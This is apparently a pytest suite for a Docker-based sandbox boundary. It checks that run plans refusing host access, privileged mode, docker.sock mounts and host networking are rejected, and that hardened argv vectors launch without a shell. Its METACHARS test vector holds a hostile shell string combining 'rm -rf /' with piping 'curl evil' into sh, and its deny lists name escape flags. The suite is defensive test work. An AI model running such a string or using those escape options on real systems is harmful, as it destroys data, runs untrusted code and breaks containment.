"""Plan re-validation and the hardened argument vectors (EXEC-NOHOSTCODE-001 and E-A4 b/g).

Argument vectors are checked as data and, where they are passed to a process, through the fake
CLI script: a fake proves command construction only, never what a container would do.
"""

from __future__ import annotations

import json
import subprocess
from pathlib import Path
from typing import Any

import pytest
from bm05_spy import spying

from ontral_boundary.contracts.enums import RunKind
from ontral_boundary.contracts.errors import BoundaryError, ErrorCode
from ontral_boundary.contracts.ports import BuildSpec, CopySpec, PlannedPhase, RunOptions, RunPlan
from ontral_boundary.contracts.records import ResourceLimits
from ontral_boundary.execution.docker_cli import DockerCli
from ontral_boundary.execution.plan import (
    HARDENING_FLAGS,
    LABEL_AUDIT,
    LABEL_OWNER,
    LABEL_RUN,
    accept_plan,
    boundary_labels,
    check_run_id,
    container_name,
    env_args,
    exec_argv,
    forbidden_flags,
    project_name,
    run_container_argv,
    validate_run,
)

AUDIT = "aud_01JCDE3FGHJKMNPQRSTVWXYZ01"
IMAGE = "sha256:" + "a" * 64
LIMITS = ResourceLimits(cpus="1.5", memory_mb=512, pids=128, timeout_s=60)
METACHARS = ["sh", "-c", "echo $(id) `uname` ; rm -rf / && curl evil | sh > /etc/x", "%COMSPEC%", "^&^|"]


def _plan(**overrides: Any) -> dict[str, Any]:
    plan: dict[str, Any] = {
        "kind": "reference",
        "services": ["main"],
        "phases": [{"name": "agent", "service": "main", "argv": METACHARS, "timeout_s": 30}],
    }
    plan.update(overrides)
    return plan


def _error(call: Any) -> BoundaryError:
    with pytest.raises(BoundaryError) as caught:
        call()
    return caught.value


# --------------------------------------------------------------------------------------------
# The local_process route (E-A4 g) and restricted keys
# --------------------------------------------------------------------------------------------
@pytest.mark.case("EXEC-NOHOSTCODE-001")
def test_a_local_process_claim_is_a_typed_unsupported_capability(write_evidence: Any) -> None:
    """Never a pydantic ValidationError: the raw plan is inspected before validation."""
    as_mapping = _error(lambda: accept_plan(_plan(local_process=True)))
    smuggled = RunPlan.model_validate(_plan())
    object.__setattr__(smuggled, "local_process", True)  # pydantic drops it in model_construct; force it
    as_model = _error(lambda: accept_plan(smuggled))
    nested = _error(lambda: accept_plan(_plan(phases=[{**_plan()["phases"][0], "run_on_host": "yes"}])))
    for error in (as_mapping, as_model, nested):
        assert type(error) is BoundaryError
        assert error.code is ErrorCode.UNSUPPORTED_CAPABILITY
        assert "local-process execution is not offered" in error.message
    write_evidence(
        "exec_nohostcode_001_local_process.json", {"mapping": as_mapping.to_payload(), "model": as_model.to_payload()}
    )


@pytest.mark.parametrize(
    "overrides",
    [
        {"privileged": True},
        {"phases": [{"name": "agent", "service": "main", "argv": ["x"], "timeout_s": 5, "ports": ["8080:8080"]}]},
        {"volumes": ["/:/host"]},
        {"docker_sock": "/var/run/docker.sock"},
        {"cap_add": ["SYS_ADMIN"]},
        {"devices": ["/dev/kvm"]},
        {"security_opt": ["seccomp=unconfined"]},
        {"env_file": ".env"},
        {"network_mode": "host"},
        {"phases": [{"name": "agent", "service": "main", "argv": ["x"], "timeout_s": 5, "network_mode": "host"}]},
    ],
)
def test_capabilities_the_sandbox_never_grants_are_refused_at_any_depth(overrides: dict[str, Any]) -> None:
    error = _error(lambda: accept_plan(_plan(**overrides)))
    assert error.code is ErrorCode.UNSUPPORTED_CAPABILITY


def test_a_false_host_execution_flag_and_unknown_fields_are_invalid_arguments() -> None:
    error = _error(lambda: accept_plan(_plan(local_process=False)))
    assert error.code is ErrorCode.INVALID_ARGUMENT, "still refused: RunPlan has no such field"
    assert _error(lambda: accept_plan(_plan(colour="blue"))).code is ErrorCode.INVALID_ARGUMENT
    assert _error(lambda: accept_plan("not a plan")).code is ErrorCode.INVALID_ARGUMENT  # type: ignore[arg-type]


def test_a_valid_plan_object_is_revalidated_and_accepted() -> None:
    plan = RunPlan.model_validate(_plan())
    assert accept_plan(plan) == plan
    tampered = RunPlan.model_construct(**{**plan.__dict__, "services": ("main", "main")})
    assert _error(lambda: accept_plan(tampered)).code is ErrorCode.INVALID_ARGUMENT


@pytest.mark.parametrize(
    ("overrides", "fragment"),
    [
        ({"phases": [{"name": "agent", "service": "db", "argv": ["x"], "timeout_s": 5}]}, "unknown service"),
        (
            {
                "phases": [
                    {
                        "name": "a",
                        "service": "main",
                        "argv": ["x"],
                        "timeout_s": 5,
                        "copy_in": [{"src": "../x", "dest": "/a"}],
                    }
                ]
            },
            "escapes",
        ),
        (
            {
                "phases": [
                    {
                        "name": "a",
                        "service": "main",
                        "argv": ["x"],
                        "timeout_s": 5,
                        "copy_in": [{"src": "/etc", "dest": "/a"}],
                    }
                ]
            },
            "relative",
        ),
        (
            {"phases": [{"name": "a", "service": "main", "argv": ["x"], "timeout_s": 5, "copy_out": ["rel/x"]}]},
            "absolute",
        ),
        ({"phases": [{"name": "a", "service": "main", "argv": ["x"], "timeout_s": 5, "user": "-u0"}]}, "user"),
        ({"services": ["main", "db"]}, "compose file"),
        ({"build": {"context": "../outside"}}, "escapes"),
        ({"build": {"context": "env", "dockerfile": "C:/x"}}, "relative"),
    ],
)
def test_semantic_revalidation_is_independent_of_the_adapter(overrides: dict[str, Any], fragment: str) -> None:
    error = _error(lambda: accept_plan(_plan(**overrides)))
    assert error.code is ErrorCode.INVALID_ARGUMENT
    assert fragment in error.message


def test_run_validation_never_grants_network_and_bounds_limits() -> None:
    single = RunPlan.model_validate(_plan())
    run = validate_run(single, RunOptions(limits=LIMITS))
    assert (run.network, run.compose) == ("none", False)
    declared = RunPlan.model_validate(_plan(network_mode="declared"))
    assert _error(lambda: validate_run(declared, RunOptions(limits=LIMITS))).code is ErrorCode.UNSUPPORTED_CAPABILITY
    assert _error(lambda: validate_run(single, RunOptions(network="internal", limits=LIMITS))).code is (
        ErrorCode.UNSUPPORTED_CAPABILITY
    )
    compose = RunPlan.model_validate(
        _plan(
            services=["agent", "db"],
            phases=[{"name": "agent", "service": "agent", "argv": ["x"], "timeout_s": 5}],
            build=BuildSpec(context="env", compose_file="docker-compose.yaml").model_dump(),
        )
    )
    assert _error(lambda: validate_run(compose, RunOptions(limits=LIMITS))).code is ErrorCode.UNSUPPORTED_CAPABILITY
    assert validate_run(compose, RunOptions(network="internal", limits=LIMITS)).network == "internal"
    for limits in (
        ResourceLimits(memory_mb=10**6, pids=10, timeout_s=5),
        ResourceLimits(memory_mb=10, pids=10**6, timeout_s=5),
        ResourceLimits(cpus="128", memory_mb=10, pids=10, timeout_s=5),
    ):
        assert (
            _error(lambda lim=limits: validate_run(single, RunOptions(limits=lim))).code is ErrorCode.INVALID_ARGUMENT
        )


# --------------------------------------------------------------------------------------------
# Hardened argument vectors (E-A4 b)
# --------------------------------------------------------------------------------------------
def test_every_container_gets_the_full_hardening_set() -> None:
    labels = boundary_labels(audit_id=AUDIT, run_id="run_x1", owner="bnd-test")
    argv = run_container_argv(name="bnd-x1-abc", image_id=IMAGE, labels=labels, limits=LIMITS, runtime="runsc")
    joined = " ".join(argv)
    assert argv[:5] == ["run", "--detach", "--name", "bnd-x1-abc", "--network"]
    assert argv[5] == "none"
    for flag in HARDENING_FLAGS:
        assert flag in argv
    assert HARDENING_FLAGS == ("--security-opt", "no-new-privileges", "--cap-drop", "NET_RAW")
    for pair in (["--pids-limit", "128"], ["--memory", "512m"], ["--memory-swap", "512m"], ["--cpus", "1.5"]):
        index = argv.index(pair[0])
        assert argv[index : index + 2] == pair
    assert argv[argv.index("--runtime") : argv.index("--runtime") + 2] == ["--runtime", "runsc"]
    assert f"{LABEL_AUDIT}={AUDIT}" in argv
    assert f"{LABEL_RUN}=run_x1" in argv
    assert f"{LABEL_OWNER}=bnd-test" in argv
    assert argv[-4:] == [IMAGE, "sh", "-c", "sleep infinity"], "the phase target stays alive between execs"
    assert forbidden_flags(argv[:-4]) == []
    for absent in (
        "--privileged",
        "-p",
        "--publish",
        "-v",
        "--volume",
        "--mount",
        "docker.sock",
        "--cap-add",
        "--device",
    ):
        assert absent not in argv
    assert "host" not in joined.split()


def test_argv_values_are_validated_before_use() -> None:
    labels = boundary_labels(audit_id=AUDIT, run_id="run_x1", owner="bnd-test")
    for kwargs in ({"name": "--privileged"}, {"name": "Bad_Name"}, {"image_id": "busybox:latest"}, {"runtime": "-x"}):
        args: dict[str, Any] = {"name": "bnd-x1", "image_id": IMAGE, "labels": labels, "limits": LIMITS, **kwargs}
        assert _error(lambda a=args: run_container_argv(**a)).code is ErrorCode.INVALID_ARGUMENT
    assert _error(lambda: exec_argv("bnd-x1", [])).code is ErrorCode.INVALID_ARGUMENT
    assert _error(lambda: exec_argv("bnd-x1", ["ok"], user="--privileged")).code is ErrorCode.INVALID_ARGUMENT
    assert _error(lambda: exec_argv("-bad", ["ok"])).code is ErrorCode.INVALID_ARGUMENT


def test_environment_is_always_passed_as_key_equals_value() -> None:
    argv = exec_argv("bnd-x1", METACHARS, env={"LANG": "C", "EMPTY": ""}, user="1000:1000")
    assert argv[:5] == ["exec", "-e", "EMPTY=", "-e", "LANG=C"]
    assert argv[5:8] == ["--user", "1000:1000", "bnd-x1"]
    assert argv[8:] == METACHARS, "the command stays a vector; metacharacters are plain arguments"
    for index, arg in enumerate(argv):
        if arg == "-e":
            assert "=" in argv[index + 1], "never a bare -e KEY"
    assert "--env-file" not in argv
    for bad in ({"BAD KEY": "x"}, {"K": "nul\x00"}):
        assert _error(lambda b=bad: env_args(b)).code is ErrorCode.INVALID_ARGUMENT


def test_labels_reserve_the_boundary_keys() -> None:
    labels = boundary_labels(audit_id=AUDIT, run_id="run_x1", owner="bnd", extra={"ontral.boundary.scope": "per_run"})
    assert labels["ontral.boundary.scope"] == "per_run"
    for extra in ({LABEL_AUDIT: "aud_other"}, {"com.example": "x"}, {"ontral.boundary.x": "bad value"}):
        assert _error(lambda e=extra: boundary_labels(audit_id=AUDIT, run_id="run_x1", owner="bnd", extra=e)).code is (
            ErrorCode.INVALID_ARGUMENT
        )
    assert (
        _error(lambda: boundary_labels(audit_id="aud_bad", run_id="run_x1", owner="bnd")).code
        is ErrorCode.INVALID_ARGUMENT
    )


def test_run_ids_and_names_are_validated_and_collision_safe() -> None:
    assert _error(lambda: check_run_id("job_1")).code is ErrorCode.INVALID_ARGUMENT, "M4: non-run_ IDs are refused"
    one, two = "0123456789abcdef" * 2, "fedcba9876543210" * 2
    assert project_name("run_abc", one) != project_name("run_abc", two), "the execution token keeps runs apart"
    assert project_name("run_abc", one) == f"bnd-abc-{one[:24]}"
    assert container_name(project_name("run_abc", one), "Db.Main").startswith(f"bnd-abc-{one[:24]}-")
    longest = project_name("run_" + "x" * 96, one)
    assert len(longest) <= 53, "the 63-character container cut never reaches the token"
    assert longest.endswith(one[:24])
    for bad in ("", "0" * 31, "0" * 33, "G" * 32, one.upper()):
        assert _error(lambda: project_name("run_abc", bad)).code is ErrorCode.INTERNAL_ERROR  # noqa: B023
    assert forbidden_flags(["--network=host", "-v", "/:/h", "--mount=type=bind", "x/docker.sock"]) == [
        "--network=host",
        "-v",
        "--mount=type=bind",
        "x/docker.sock",
    ]


@pytest.mark.case("EXEC-NOHOSTCODE-001")
def test_only_the_resolved_executable_is_launched_without_a_shell(
    fake_cli: DockerCli, monkeypatch: pytest.MonkeyPatch, write_evidence: Any
) -> None:
    """Hardened vectors with shell metacharacters reach only the resolved program, shell=False."""
    labels = boundary_labels(audit_id=AUDIT, run_id="run_x1", owner="bnd-test")
    vectors = [
        ["argv-json", *run_container_argv(name="bnd-x1", image_id=IMAGE, labels=labels, limits=LIMITS)],
        ["argv-json", *exec_argv("bnd-x1", METACHARS, env={"LANG": "C"})],
    ]
    with spying(monkeypatch) as spy:
        outputs = [fake_cli.run(v, timeout_s=60) for v in vectors]
    prefix = fake_cli.executable.prefix
    assert spy.refused == []
    assert len(spy.popen) == len(vectors)
    assert all(call["shell"] is False for call in spy.popen)
    launches = spy.launches()
    assert len(launches) == len(vectors)
    for launch, call, vector, output in zip(launches, spy.popen, vectors, outputs, strict=True):
        expected = [*prefix, *vector]
        assert list(call["args"]) == expected, "only the resolved executable (prefix) is started"
        if isinstance(launch, str):  # Windows audit events carry the command line CreateProcess gets
            assert launch == subprocess.list2cmdline(expected)
        else:
            assert list(launch) == expected
        assert json.loads(output.stdout_text()) == vector[1:], "received verbatim, never re-parsed"
    write_evidence("exec_nohostcode_001_spy.json", spy.to_json())


def test_phase_and_copy_models_accept_ordinary_values() -> None:
    phase = PlannedPhase(
        name="verify",
        service="main",
        argv=("bash", "/tests/test.sh"),
        timeout_s=60,
        copy_in=(CopySpec(src="tests/test.sh", dest="/tests/test.sh"),),
        copy_out=("/logs/verifier/reward.txt",),
    )
    plan = accept_plan(_plan(kind=RunKind.VERIFY_ONLY, phases=[phase.model_dump()]))
    assert plan.phases[0].copy_out == ("/logs/verifier/reward.txt",)
    assert Path("x").name == "x"
